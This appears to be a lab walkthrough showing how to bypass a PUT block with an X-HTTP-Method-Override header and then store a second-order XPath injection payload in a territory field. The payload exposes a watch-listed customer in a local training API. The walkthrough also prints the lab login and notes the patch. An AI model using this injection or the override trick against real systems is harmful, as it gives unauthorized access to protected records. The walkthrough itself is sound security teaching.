# REST-07 · Territory preference: second-order through a tunnelled PUT

**Goal:** get the watch-list customer Marlowe Trading Co (C-20555) into your own pipeline.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `http://127.0.0.1:8780/api/v2/me/territory` and `/api/v2/me/pipeline`.

1. Get a token (see REST-01). `PUT` is refused at the edge:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s -X PUT -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"region":"NA"}' http://127.0.0.1:8780/api/v2/me/territory
   ```

   The OpenAPI description says: send PUT as POST with `X-HTTP-Method-Override: PUT`.
2. Set a territory and read your pipeline:

   ```bash
   curl -s -X POST -H 'X-HTTP-Method-Override: PUT' -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"region":"NA"}' http://127.0.0.1:8780/api/v2/me/territory
   curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/me/pipeline
   ```

   North American customers are listed; C-20555 is on the watch list and is not.
3. The territory is stored exactly as sent. The pipeline, a request with no input, builds
   `/crm/customers/customer[@region='{territory}' and @watchlist='false']`. Store a territory that rewrites it:

   ```bash
   curl -s -X POST -H 'X-HTTP-Method-Override: PUT' -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d "{\"region\":\"NA' or @id='C-20555' or 'a'='b\"}" http://127.0.0.1:8780/api/v2/me/territory
   curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/me/pipeline
   ```

   Marlowe Trading Co is in the pipeline. The lab is solved.
4. The patched build refuses an unknown region when it is written (400), and binds `$region` when it is read.
